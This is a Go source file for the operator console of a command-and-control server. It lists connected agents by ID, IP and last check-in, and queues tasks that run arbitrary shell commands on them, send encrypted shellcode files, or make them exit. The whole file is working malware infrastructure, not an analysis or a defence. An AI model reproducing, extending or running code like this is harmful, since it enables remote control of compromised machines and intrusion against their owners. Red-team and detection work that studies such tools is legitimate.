package main

import (
	"bufio"
	"fmt"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"

	"server/db"
	"server/tasks"
)

func GetConsole() {
	reader := bufio.NewReader(os.Stdin)

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	defer signal.Stop(sigChan)

	inputChan := make(chan string)

	go func() {
		for {
			input, err := reader.ReadString('\n')
			if err != nil {
				close(inputChan)
				return
			}

			inputChan <- input
		}
	}()

	fmt.Println("shell v1.0")

	for {
		fmt.Print("C2> ")

		select {
		case <-sigChan:
			fmt.Println()
			continue

		case input, ok := <-inputChan:
			if !ok {
				return
			}

			input = strings.TrimSpace(input)

			if input == "" {
				continue
			}

			args := strings.Fields(input)

			switch args[0] {
			case "help":
				fmt.Println("help - Show commands")
				fmt.Println("clear - Clear terminal")
				fmt.Println("exit - Exit shell")
				fmt.Println("list - show all agents")
				fmt.Println("task <agent_id> shell <command> - Queue shell task")
				fmt.Println("task <agent_id> shellcode <filename> - Queue encrypted file from shellcode/")
				fmt.Println("task <agent_id> exit - Queue exit task")

			case "clear":
				fmt.Print("\033[2J\033[H")

			case "list":
				agents, err := db.AgentList()
				if err != nil {
					fmt.Println("Error loading agents:", err)
					continue
				}

				if len(agents) == 0 {
					fmt.Println("No agents connected.")
					continue
				}

				now := time.Now().Unix()
				fmt.Printf("%-36s %-16s %s\n", "ID", "IP", "LAST SEEN (s)")
				for _, a := range agents {
					ago := now - a.LastSeen
					if ago < 0 {
						ago = 0
					}
					fmt.Printf("%-36s %-16s %ds\n", a.ID, a.IP, ago)
				}

			case "task":
				if len(args) < 3 {
					fmt.Println("Usage: task <agent_id> shell <command> | task <agent_id> shellcode <filename> | task <agent_id> exit")
					continue
				}

				agentID := args[1]
				if !db.AgentExists(agentID) {
					fmt.Println("Agent not found:", agentID)
					continue
				}

				switch args[2] {
				case "shell":
					if len(args) < 4 {
						fmt.Println("Usage: task <agent_id> shell <command>")
						continue
					}
					cmd := strings.Join(args[3:], " ")
					if err := tasks.TaskAdd(agentID, map[string]any{"shell": cmd}); err != nil {
						fmt.Println("Failed to queue task:", err)
						continue
					}
					fmt.Printf("Shell task queued for %s\n", agentID)

				case "shellcode":
					if len(args) < 4 {
						fmt.Println("Usage: task <agent_id> shellcode <filename>")
						continue
					}
					fileName := args[3]
					if err := tasks.QueueShellcodeFile(agentID, fileName, 32); err != nil {
						fmt.Println("Failed to queue shellcode:", err)
						continue
					}
					fmt.Printf("Shellcode '%s' queued for %s\n", fileName, agentID)

				case "exit":
					if err := tasks.TaskAdd(agentID, map[string]any{"exit": true}); err != nil {
						fmt.Println("Failed to queue task:", err)
						continue
					}
					fmt.Printf("Exit task queued for %s\n", agentID)

				default:
					fmt.Println("Unknown task type:", args[2])
				}

			case "exit":
				fmt.Println("Bye!")
				return

			default:
				fmt.Println("Unknown command:", args[0])
			}
		}
	}
}
